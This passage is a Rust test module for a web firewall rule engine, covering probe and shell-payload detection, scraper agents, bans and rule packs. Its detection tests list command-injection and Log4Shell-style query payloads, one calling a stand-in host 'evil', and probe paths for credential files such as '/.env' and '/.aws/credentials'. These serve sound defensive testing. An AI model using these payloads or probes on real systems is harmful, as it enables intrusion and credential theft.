        assert_eq!(
            store.check_request(&info("/.git/config", "", "127.0.0.1")),
            Decision::Pass
        );
    }

    #[test]
    fn dry_run_records_without_blocking() {
        let (store, _dir) = temp_store();
        // The scanner ships in simulation.
        let scanner = RequestInfo {
            host_id: "web",
            method: "GET",
            path: "/",
            query: "",
            client_ip: "203.0.113.11",
            user_agent: "nikto/2.5",
            profile: "",
            asn: None,
            asn_class: "",
        };
        assert_eq!(store.check_request(&scanner), Decision::Pass);
        assert!(store.is_banned("203.0.113.11").is_none());
        let overview = store.overview();
        let recent = overview["recent"].as_array().expect("recent");
        assert!(
            recent
                .iter()
                .any(|hit| hit["rule_id"] == "scanner-agents" && hit["simulated"] == true)
        );
    }

    #[test]
    fn a_new_builtin_joins_the_hosts_that_carry_the_whole_set() {
        let dir = tempfile::tempdir().expect("temporary");
        let rules_path = dir.path().join("rules.json");
        let bans_path = dir.path().join("bans.json");
        // An installation seeded by an earlier version: the 404 rule does not exist there yet.
        let old: Vec<Rule> = builtin_rules()
            .into_iter()
            .filter(|rule| rule.id != "scanner-404-storm")
            .collect();
        let adopted: Vec<Binding> = old
            .iter()
            .map(|rule| Binding {
                rule_id: rule.id.clone(),
                enabled: true,
                dry_run: None,
                action: None,
            })
            .collect();
        // "curado" was configured by hand: no builtins but one.
        let curated = vec![Binding {
            rule_id: "exploits-paths".to_string(),
            enabled: true,
            dry_run: None,
            action: None,
        }];
        let file = json!({
            "rules": old,
            "bindings": { "web": adopted, "curado": curated },
        });
        std::fs::write(&rules_path, serde_json::to_vec_pretty(&file).expect("json"))
            .expect("write");

        let store = RuleStore::load(&rules_path, &bans_path);
        assert!(store.get("scanner-404-storm").is_some());
        let bound = |store: &RuleStore, host: &str| -> bool {
            store
                .host_bindings(host)
                .iter()
                .any(|binding| binding.rule_id == "scanner-404-storm")
        };
        assert!(
            bound(&store, "web"),
            "the whole builtin set adopts the new one"
        );
        assert!(!bound(&store, "curado"), "a hand-picked list is left alone");

        // Persisted with the bindings: the next boot does not have to guess again.
        let reloaded = RuleStore::load(&rules_path, &bans_path);
        let count = reloaded
            .host_bindings("web")
            .iter()
            .filter(|binding| binding.rule_id == "scanner-404-storm")
            .count();
        assert_eq!(count, 1);
    }

    #[test]
    fn builtin_rules_cannot_be_deleted() {
        let (store, _dir) = temp_store();
        let err = store
            .delete("login-bruteforce")
            .expect_err("it is not deleted");
        assert!(err.contains("disabled"));
    }

    #[test]
    fn validates_regex_and_status() {
        let mut rule = builtin_rules().remove(0);
        rule.id.clear();
        rule.when.path = "(".to_string();
        assert!(validate(&rule).is_err());

        let mut rule = builtin_rules().remove(0);
        rule.when.status = vec![401];
        rule.action.kind = ActionKind::Block;
        assert!(validate(&rule).is_err());
    }

    #[test]
    fn simulation_counts_per_ip() {
        let (store, _dir) = temp_store();
        let samples: Vec<RequestSample> = [
            "203.0.113.20",
            "203.0.113.20",
            "203.0.113.20",
            "203.0.113.21",
        ]
        .iter()
        .enumerate()
        .map(|(index, ip)| RequestSample {
            host_id: "web".to_string(),
            method: "POST".to_string(),
            profile: String::new(),
            // A flow carries path and query together; a log line brings them apart.
            path: "/login".to_string(),
            query: if index == 0 {
                "next=/panel".to_string()
            } else {
                String::new()
            },
            client_ip: ip.to_string(),
            agent: "Mozilla/5.0".to_string(),
            status: Some(401),
            at_ms: 1_000 + index as u64,
        })
        .collect();
        let result = store
            .simulate("login-bruteforce", &samples)
            .expect("simulates");
        let offenders = result["offenders"].as_array().expect("offenders");
        assert_eq!(offenders.len(), 1);
        assert_eq!(offenders[0]["ip"], "203.0.113.20");
        assert_eq!(offenders[0]["hits"], 3);
    }

    #[test]
    fn the_daily_cap_stops_the_escalation() {
        let (store, _dir) = temp_store();
        let req = RequestInfo {
            host_id: "web",
            method: "POST",
            path: "/login",
            query: "",
            client_ip: "203.0.113.30",
            user_agent: "Mozilla/5.0",
            profile: "",
            asn: None,
            asn_class: "",
        };
        let mut bans = 0;
        for _ in 0..10 {
            for _ in 0..3 {
                store.observe_response(&req, 401);
            }
            if store.is_banned("203.0.113.30").is_some() {
                bans += 1;
                store.unban("203.0.113.30");
            }
        }
        // max_per_day = 3 en la regla de login.
        assert_eq!(bans, 3);
    }

    #[test]
    fn the_library_does_nothing_without_a_binding() {
        let (store, _dir) = temp_store();
        let otro = RequestInfo {
            host_id: "otro",
            method: "GET",
            path: "/.git/config",
            query: "",
            client_ip: "203.0.113.40",
            user_agent: "curl/8",
            profile: "",
            asn: None,
            asn_class: "",
        };
        // A host without bindings does not inherit the library.
        assert_eq!(store.check_request(&otro), Decision::Pass);
        // Seeding it makes it adopt the builtin rules; removing one makes it stop seeing it.
        store.ensure_host("otro");
        assert_eq!(store.check_request(&otro).status(), Some(404));
        assert!(store.remove_binding("otro", "exploits-paths"));
        assert_eq!(store.check_request(&otro), Decision::Pass);
    }

    #[test]
    fn the_host_can_override_the_parameters() {
        let (store, _dir) = temp_store();
        let rule = store.get("exploits-paths").expect("rule");
        let mut action = rule.action.clone();
        action.status = 410;
        store
            .upsert_binding(
                "web",
                Binding {
                    rule_id: rule.id.clone(),
                    enabled: true,
                    dry_run: None,
                    action: Some(action),
                },
            )
            .expect("binding");
        let decision = store.check_request(&info("/.git/config", "", "203.0.113.41"));
        assert_eq!(decision.status(), Some(410));
        // Another host keeps the library's 404.
        store.ensure_host("otro");
        let otro = RequestInfo {
            host_id: "otro",
            method: "GET",
            path: "/.git/config",
            query: "",
            client_ip: "203.0.113.42",
            user_agent: "curl/8",
            profile: "",
            asn: None,
            asn_class: "",
        };
        assert_eq!(store.check_request(&otro).status(), Some(404));
    }

    #[test]
    fn a_dom_rule_rewrites_only_its_host() {
        let (store, _dir) = temp_store();
        let rule = store
            .create(Rule {
                id: String::new(),
                name: "Inject banner".to_string(),
                description: String::new(),
                enabled: true,
                dry_run: false,
                builtin: false,
                builtin_rev: 0,
                host_id: String::new(),
                when: Conditions {
                    path: "^/$".to_string(),
                    ..Conditions::default()
                },
                threshold: 0,
                window_s: 0,
                action: Action {
                    kind: ActionKind::Dom,
                    find: "</body>".to_string(),
                    replace: "<script src=\"/banner.js\"></script></body>".to_string(),
                    ..Action::default()
                },
                created_at_ms: 0,
            })
            .expect("DOM rule");
        // Without a binding it touches nothing.
        assert!(store.rewrites(&info("/", "", "203.0.113.50")).is_empty());
        store
            .upsert_binding(
                "web",
                Binding {
                    rule_id: rule.id.clone(),
                    enabled: true,
                    dry_run: None,
                    action: None,
                },
            )
            .expect("binding");
        let rewrites = store.rewrites(&info("/", "", "203.0.113.50"));
        assert_eq!(rewrites.len(), 1);
        let body = rewrites[0].apply(b"<html><body>hello</body></html>");
        let text = String::from_utf8_lossy(&body);
        assert!(text.contains("banner.js"));
        // A path that does not match does not rewrite.
        assert!(
            store
                .rewrites(&info("/otra", "", "203.0.113.50"))
                .is_empty()
        );
    }

    #[test]
    fn a_dom_rule_needs_a_condition_and_a_regex() {
        let mut rule = builtin_rules().remove(0);
        rule.id.clear();
        rule.action.kind = ActionKind::Dom;
        rule.action.find = "(".to_string();
        assert!(validate(&rule).is_err());
        rule.action.find = "</body>".to_string();
        // The builtin only has a path: that is fine; with neither path nor query, no.
        rule.when.path.clear();
        assert!(validate(&rule).is_err());
    }

    // ─── Probe, flood and agent builtins ───

    /// Matches a builtin exactly as the engine does, decoded view included.
    fn builtin_matches(id: &str, req: &RequestInfo<'_>) -> bool {
        let rule = builtin_rules()
            .into_iter()
            .find(|rule| rule.id == id)
            .unwrap_or_else(|| panic!("no builtin {id}"));
        let (path, query) = decoded_uri(req);
        let seen = RequestInfo {
            path: &path,
            query: &query,
            ..*req
        };
        matches_request(&Compiled::try_new(rule).expect("compiles"), &seen, false)
    }

    fn request<'a>(path: &'a str, query: &'a str, agent: &'a str) -> RequestInfo<'a> {
        RequestInfo {
            host_id: "web",
            method: "GET",
            path,
            query,
            client_ip: "198.51.100.7",
            user_agent: agent,
            profile: "",
            asn: None,
            asn_class: "",
        }
    }

    #[test]
    fn every_builtin_compiles() {
        for rule in builtin_rules() {
            Compiled::try_new(rule.clone()).unwrap_or_else(|err| panic!("{}: {err}", rule.id));
            validate(&rule).unwrap_or_else(|err| panic!("{}: {err}", rule.id));
        }
    }

    #[test]
    fn the_shell_rule_catches_payloads_and_leaves_queries_alone() {
        for query in [
            "c=;cat /etc/passwd",
            "f=php://input",
            "u=file:///etc/passwd",
            "x=${jndi:ldap://host/a}",
            "c=$(id)",
            "c=|sh",
            "include=auto_prepend_file=http://evil/x",
        ] {
            assert!(
                builtin_matches("exploits-shell", &request("/", query, "Mozilla/5.0")),
                "{query}"
            );
        }
        for query in [
            "",
            "q=precio&tax=2",
            "s=catalogo",
            "id=42&page=3",
            "a=1&b=2",
        ] {
            assert!(
                !builtin_matches("exploits-shell", &request("/", query, "Mozilla/5.0")),
                "{query}"
            );
        }
    }

    #[test]
    fn the_probe_rule_knows_paths_and_leaves_ordinary_words_alone() {
        for path in [
            "/.env",
            "/.git/config",
            "/.aws/credentials",
            "/blog/wp-config.php",
            "/backups/dump.sql",
            "/actuator/health",
            "/server-status",
        ] {
            assert!(
                builtin_matches("probe-404", &request(path, "", "Mozilla/5.0")),
                "{path}"
            );
        }
        for path in [
            "/",
            "/index.html",
            "/api/envios",
            "/productos/configurador",
            "/blog/como-configurar-mi-router",
        ] {
            assert!(
                !builtin_matches("probe-404", &request(path, "", "Mozilla/5.0")),
                "{path}"
            );
        }
    }

    #[test]
    fn the_scraper_rule_matches_libraries_and_a_missing_agent() {
        for agent in [
            "",
            "-",
            "curl/8.5.0",
            "Wget/1.21",
            "python-requests/2.31.0",
            "Go-http-client/1.1",
            "PostmanRuntime/7.36.0",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 HeadlessChrome/120.0",
        ] {
            assert!(
                builtin_matches("scraper-agents", &request("/", "", agent)),
                "{agent:?}"
            );
        }
        for agent in [
            "Mozilla/5.0 (X11; Linux x86_64) Firefox/141.0",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) Safari/604.1",
            "TransMule/1.0 (+https://example.com/bot)",
        ] {
            assert!(
                !builtin_matches("scraper-agents", &request("/", "", agent)),
                "{agent:?}"
            );
        }
    }

    #[test]
    fn three_probes_ban_the_scanner() {
        let (store, _dir) = temp_store();
        let req = request("/.env", "", "Mozilla/5.0");
        let req = RequestInfo {
            client_ip: "198.51.100.9",
            ..req
        };
        assert!(store.observe_response(&req, 404).is_none());
        assert!(store.observe_response(&req, 404).is_none());
        let placed = store
            .observe_response(&req, 404)
            .expect("the third probe bans");
        let ban = placed;
        assert_eq!(ban.rule_id, "probe-404", "{ban:?}");
        assert!(store.is_banned("198.51.100.9").is_some());
        // A path that is not a probe is left to the 404 storm, which needs twenty.
        assert!(
            store
                .observe_response(&request("/blog/entrada-vieja", "", "Mozilla/5.0"), 404)
                .is_none()
        );
    }

    #[test]
    fn the_write_flood_only_counts_writes_the_app_answered() {
        let rule = builtin_rules()
            .into_iter()
            .find(|rule| rule.id == "write-flood")
            .expect("write-flood");
        assert!(rule.is_response_rule());
        assert!(rule.dry_run, "it ships in simulation");
        assert_eq!(rule.when.method, "POST");
        assert!(rule.when.status.contains(&200) && rule.when.status.contains(&500));
        assert!(!rule.when.status.contains(&401) && !rule.when.status.contains(&404));
    }

    // ─── Rule packs ───

    fn portable_rule(name: &str) -> Rule {
        Rule {
            id: String::new(),
            name: name.to_string(),
            description: "a portable example".to_string(),
            enabled: true,
            dry_run: false,
            builtin: false,
            builtin_rev: 0,
            host_id: String::new(),
            when: Conditions {
                query: "(?i)union.+select".to_string(),
                ..Conditions::default()
            },
            threshold: 0,
            window_s: 0,
            action: Action {
                kind: ActionKind::Block,
                ..Action::default()
            },
            created_at_ms: 0,
        }
    }

    #[test]
    fn a_pack_travels_to_another_installation() {
        let (source, _dir) = temp_store();
        let created = source
            .create(portable_rule("SQL in the query (mine)"))
            .expect("created");
        // Only what somebody made here travels: the builtins ship with the product.
        let pack = source.export_pack(false);
        assert_eq!(pack["format"], json!(PACK_FORMAT));
        assert_eq!(pack["version"], json!(PACK_VERSION));
        let exported = pack["rules"].as_array().expect("rules");
        assert_eq!(exported.len(), 1, "{exported:?}");
        assert_eq!(exported[0]["name"], json!(created.name));
        // …and the whole set is there when it is asked for, to read it.
        let full = source.export_pack(true);
        assert_eq!(
            full["rules"].as_array().map(Vec::len),
            Some(builtin_rules().len() + 1)
        );

        let (target, _dir2) = temp_store();
        let report = target.import_pack(&pack, false).expect("import");
        assert_eq!(report.imported.len(), 1, "{:?}", report.skipped);
        assert!(report.skipped.is_empty(), "{:?}", report.skipped);
        let landed = target.get(&report.imported[0].id).expect("stored");
        assert_eq!(landed.name, created.name);
        assert!(!landed.builtin);
        assert!(landed.host_id.is_empty());
        assert_eq!(landed.when.query, created.when.query);
        // Nothing is bound: enabling it on a host stays a decision.
        assert!(
            !target
                .host_bindings("web")
                .iter()
                .any(|binding| binding.rule_id == landed.id)
        );
    }

    #[test]
    fn a_bare_array_is_a_pack_too() {
        let (store, _dir) = temp_store();
        let report = store
            .import_pack(
                &json!([{
                    "name": "Bare rule",
                    "when": { "path": "^/zona" },
                    "action": { "kind": "block" }
                }]),
                false,
            )
            .expect("import");
        assert_eq!(report.imported.len(), 1, "{:?}", report.skipped);
        assert_eq!(report.imported[0].id, "bare-rule");
    }

    #[test]
    fn import_skips_what_it_cannot_use_and_says_why() {
        let (store, _dir) = temp_store();
        let pack = json!({
            "format": PACK_FORMAT,
            "version": PACK_VERSION,
            "rules": [
                { "name": "Broken regex", "when": { "path": "x(" }, "action": { "kind": "block" } },
                { "name": "Login brute force", "when": { "status": [401] }, "action": { "kind": "ban" } },
                { "name": "Duplicate", "when": { "path": "^/a" }, "action": { "kind": "block" } },
                { "name": "Duplicate", "when": { "path": "^/b" }, "action": { "kind": "block" } },
                { "name": "No conditions", "when": {}, "action": { "kind": "block" } }
            ]
        });
        let report = store.import_pack(&pack, false).expect("import");
        assert_eq!(report.imported.len(), 1, "{:?}", report.skipped);
        assert_eq!(report.imported[0].name, "Duplicate");
        let reasons: Vec<&str> = report
            .skipped
            .iter()
            .map(|skip| skip.reason.as_str())
            .collect();
        assert!(
            reasons.iter().any(|reason| reason.starts_with("path:")),
            "{reasons:?}"
        );
        assert!(
            reasons
                .iter()
                .any(|reason| reason == &"a builtin rule carries that name")
        );
        assert!(
            reasons
                .iter()
                .any(|reason| reason == &"a rule with that name already exists")
        );
        assert!(
            reasons
                .iter()
                .any(|reason| reason == &"the rule has no conditions")
        );
    }

    #[test]
    fn a_foreign_file_is_refused() {
        let (store, _dir) = temp_store();
        assert!(
            store
                .import_pack(&json!({ "format": "other" }), false)
                .is_err()
        );
        assert!(store.import_pack(&json!({ "rules": [] }), false).is_ok());
        assert!(store.import_pack(&json!({ "hosts": [] }), false).is_err());
        assert!(store.import_pack(&json!("texto"), false).is_err());
        assert!(
            store
                .import_pack(
                    &json!({ "format": PACK_FORMAT, "version": 99, "rules": [] }),
                    false
                )
                .is_err(),
            "a newer pack is not guessed at"
        );
    }

    #[test]
    fn replace_updates_in_place_and_never_touches_a_builtin() {
        let (store, _dir) = temp_store();
        let first = json!({ "rules": [{
            "name": "Mine",
            "description": "v1",
            "when": { "path": "^/uno" },
            "action": { "kind": "block" }
        }]});
        let created = store
            .import_pack(&first, false)
            .expect("import")
            .imported
            .remove(0);
        // The operator turned it off on one host: a reimport must not switch it back on.
        store
            .upsert_binding(
                "web",
                Binding {
                    rule_id: created.id.clone(),
                    enabled: false,
                    dry_run: None,
                    action: None,
                },
            )
            .expect("binding");

        let second = json!({ "rules": [
            { "name": "Mine", "description": "v2", "when": { "path": "^/dos" }, "action": { "kind": "block" } },
            { "name": "Login brute force", "when": { "status": [401] }, "action": { "kind": "ban" } }
        ]});
        let report = store.import_pack(&second, true).expect("reimport");
        assert_eq!(report.updated.len(), 1, "{:?}", report.skipped);
        assert_eq!(report.imported.len(), 0);
        assert!(
            report
                .skipped
                .iter()
                .any(|skip| skip.reason == "a builtin rule carries that name")
        );
        let updated = store.get(&created.id).expect("still there");
        assert_eq!(updated.description, "v2");
        assert_eq!(updated.when.path, "^/dos");
        let binding = store
            .host_bindings("web")
            .into_iter()
            .find(|binding| binding.rule_id == created.id)
            .expect("binding");
        assert!(!binding.enabled, "the host's decision survives a reimport");
    }

    #[test]
    fn a_ban_that_expired_is_still_in_the_history() {
        let (store, dir) = temp_store();
        let ban = store
            .ban_manual("203.0.113.42", 60, "a probe")
            .expect("manual ban");
        assert_eq!(store.ban_history().len(), 1);

        // Lifted and expired, but still the answer to "who was that address?".
        assert!(store.unban(&ban.ip));
        assert!(store.bans().is_empty());
        let history = store.ban_history();
        assert_eq!(history[0].ip, "203.0.113.42");
        assert!(history[0].manual);
        assert_eq!(history[0].reason, "a probe");

        // And it crosses the restart with the bans.
        let restarted = RuleStore::load(
            &dir.path().join("rules.json"),
            &dir.path().join("bans.json"),
        );
        let history = restarted.ban_history();
        assert_eq!(history.len(), 1, "the log survived");
        assert_eq!(history[0].until_ms, ban.until_ms);
        assert!(dir.path().join("ban-history.json").exists());
    }

    #[test]
    fn the_retired_visitor_ban_store_is_deleted_on_boot() {
        let dir = tempfile::tempdir().expect("temporary");
        let rules_path = dir.path().join("rules.json");
        let bans_path = dir.path().join("bans.json");
        let profiles_path = dir.path().join("profiles.json");
        std::fs::write(&profiles_path, r#"{"version":1,"bans":[]}"#).expect("seed");
        let store = RuleStore::load(&rules_path, &bans_path);
        assert!(
            !profiles_path.exists(),
            "the retired store is removed on boot"
        );
        store
            .ban_manual("203.0.113.9", 60, "a probe")
            .expect("manual ban");
        assert!(
            !profiles_path.exists(),
            "nothing writes the retired store back"
        );
    }

    #[test]
    fn the_ban_history_keeps_the_last_five_hundred() {
        let (store, _dir) = temp_store();
        let mut last = String::new();
        for index in 0..(BAN_HISTORY + 5) {
            last = format!("10.0.{}.{}", index / 250, index % 250);
            store.ban_manual(&last, 60, "filler").expect("ban");
        }
        let history = store.ban_history();
        assert_eq!(history.len(), BAN_HISTORY, "the log is bounded");
        assert_eq!(history[0].ip, last, "newest first");
    }

    #[test]
    fn with_the_history_off_no_file_is_written() {
        let (store, dir) = temp_store();
        store.set_history(false);
        assert!(!store.history_on_disk());
        store
            .ban_manual("203.0.113.77", 60, "no disk")
            .expect("ban");
        assert!(!dir.path().join("ban-history.json").exists());

        // The bans themselves are live state: they keep being written either way.
        assert_eq!(store.bans().len(), 1);
        assert!(dir.path().join("bans.json").exists());

        // Back on: from then on the log is written again.
        store.set_history(true);
        store
            .ban_manual("203.0.113.78", 60, "disk again")
            .expect("ban");
        assert!(dir.path().join("ban-history.json").exists());
        assert_eq!(store.ban_history().len(), 2);
    }

    #[test]
    fn ipv6_bans_and_prefix_bans_cover_their_network() {
        let (store, _dir) = temp_store();
        let ban = store
            .ban_manual("2001:db8:1:2::5", 600, "rotating inside the prefix")
            .expect("ban");
        assert_eq!(ban.ip, "2001:db8:1:2::/64");
        assert!(store.is_banned("2001:db8:1:2::5").is_some());
        assert!(store.is_banned("2001:db8:1:2:ffff::1").is_some());
        assert!(store.is_banned("2001:db8:1:3::1").is_none());
        assert!(store.unban("2001:db8:1:2::999"));
        assert!(store.is_banned("2001:db8:1:2::5").is_none());

        let prefix = store
            .ban_community("198.51.100.0/24", 600, "drop", "DROP", "listed")
            .expect("prefix ban");
        assert_eq!(prefix.ip, "198.51.100.0/24");
        assert!(store.is_banned("198.51.100.7").is_some());
        assert!(store.is_banned("198.51.101.7").is_none());
    }

    #[test]
    fn manual_ban_targets_reject_zero_prefixes_and_normalise() {
        assert!(canonical_ban_target("0.0.0.0/0").is_err());
        assert!(canonical_ban_target("::/0").is_err());
        assert_eq!(
            canonical_ban_target("198.51.100.7/24").unwrap(),
            "198.51.100.0/24"
        );
        assert!(canonical_ban_target("not-an-ip").is_err());
    }

    #[test]
    fn asn_conditions_parse_and_match() {
        assert_eq!(
            parse_asn_list("AS15169|13335, 2906").unwrap(),
            vec![15169, 13335, 2906]
        );
        assert_eq!(parse_asn_list("as13335").unwrap(), vec![13335]);
        assert!(parse_asn_list("AS0").is_none());
        assert!(parse_asn_list("nope").is_none());
        assert!(asn_matches("15169|13335", Some(13335)));
        assert!(!asn_matches("15169", Some(13335)));
        assert!(!asn_matches("15169", None));
    }
}
